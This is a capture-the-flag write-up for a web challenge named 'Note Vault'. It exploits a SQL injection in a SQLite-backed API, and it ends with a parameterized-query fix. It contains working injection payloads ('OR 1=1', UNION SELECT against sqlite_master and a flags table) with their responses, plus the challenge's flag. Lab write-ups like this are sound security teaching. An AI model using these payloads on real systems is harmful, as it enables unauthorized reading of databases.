# Note Vault Write-up

## Challenge Summary

- Challenge: `Note Vault`
- Category: Web
- Goal: retrieve the flag from the backend database
- Flag: `FCTF{union_select_to_the_rescue}`

## Initial Observation

The application exposes a single API endpoint:

```text
GET /api/note?id=1
```

The response is unusually verbose. For example, requesting `id=1` returns not only the note data, but also the SQL query used by the backend:

```json
{
  "ok": true,
  "query": "SELECT title, content FROM notes WHERE id = 1",
  "rows": [
    {
      "content": "This vault stores internal notes by numeric ID.",
      "title": "Welcome"
    }
  ]
}
```

This is already a strong sign that the parameter is being inserted directly into the SQL statement.

## Step 1. Confirm SQL Injection

A simple boolean payload confirms that `id` is injectable:

```text
id=1 OR 1=1
```

The backend executes:

```sql
SELECT title, content FROM notes WHERE id = 1 OR 1=1
```

and returns all visible note rows:

```json
{
  "ok": true,
  "query": "SELECT title, content FROM notes WHERE id = 1 OR 1=1",
  "rows": [
    {"title":"Welcome","content":"This vault stores internal notes by numeric ID."},
    {"title":"Dev Note","content":"Do not expose sensitive tables to API users."},
    {"title":"TODO","content":"Review SQL query building logic before release."}
  ]
}
```

At this point the issue is clearly a classic SQL injection.

## Step 2. Determine the Number of Columns

The original query selects two columns:

```sql
SELECT title, content FROM notes WHERE id = ...
```

So a `UNION SELECT` payload must also return two columns.

Testing with a single-column union:

```text
id=1 UNION SELECT 1
```

produces:

```json
{
  "error": "SELECTs to the left and right of UNION do not have the same number of result columns",
  "ok": false
}
```

That confirms we need exactly two columns.

## Step 3. Enumerate the Database Schema

The backend appears to be SQLite, and SQLite stores schema metadata in `sqlite_master`.

Using:

```text
id=0 UNION SELECT name, sql FROM sqlite_master WHERE type="table"
```

returns:

```json
{
  "ok": true,
  "query": "SELECT title, content FROM notes WHERE id = 0 UNION SELECT name, sql FROM sqlite_master WHERE type=\"table\"",
  "rows": [
    {
      "title": "flags",
      "content": "CREATE TABLE flags (\n                id INTEGER PRIMARY KEY,\n                flag TEXT NOT NULL\n            )"
    },
    {
      "title": "notes",
      "content": "CREATE TABLE notes (\n                id INTEGER PRIMARY KEY,\n                title TEXT NOT NULL,\n                content TEXT NOT NULL\n            )"
    }
  ]
}
```

This immediately reveals the interesting table:

```text
flags(id, flag)
```

## Step 4. Extract the Flag

Now that the schema is known, extracting the flag is straightforward.

Because the original query returns two columns, we can map the flag value into both output columns:

```text
id=0 UNION SELECT flag, flag FROM flags
```

The response contains the flag directly:

```json
{
  "ok": true,
  "query": "SELECT title, content FROM notes WHERE id = 0 UNION SELECT flag, flag FROM flags",
  "rows": [
    {
      "title": "FCTF{union_select_to_the_rescue}",
      "content": "FCTF{union_select_to_the_rescue}"
    }
  ]
}
```

## Why the Exploit Works

The vulnerability exists because user input is concatenated directly into a SQL query instead of being passed as a parameter.

The backend is effectively doing something like:

```python
query = f"SELECT title, content FROM notes WHERE id = {id}"
```

That means an attacker can inject arbitrary SQL fragments:

- boolean logic: `1 OR 1=1`
- comments: `1--`
- unions: `0 UNION SELECT ...`

Once `UNION SELECT` is available, reading arbitrary tables becomes trivial.

## Reproduction Payloads

Useful payloads used during exploitation:

```text
1 OR 1=1
1 UNION SELECT 1
0 UNION SELECT name, sql FROM sqlite_master WHERE type="table"
0 UNION SELECT flag, flag FROM flags
```

## Exploit Script

A step-by-step exploit script is included here:

- [solve.py](</d:/ctf/iahn/Note Vault/solve.py>)

Run it with:

```powershell
cd "d:\ctf\iahn\Note Vault"
python solve.py
```

## Security Fix

The correct fix is to use parameterized queries instead of string concatenation.

Unsafe:

```python
query = f"SELECT title, content FROM notes WHERE id = {id}"
```

Safe:

```python
cursor.execute("SELECT title, content FROM notes WHERE id = ?", (id,))
```

Additionally:

- do not expose raw SQL queries in API responses
- do not expose database error messages to users
- validate that `id` is an integer before sending it to the database

## Final Flag

```text
FCTF{union_select_to_the_rescue}
```
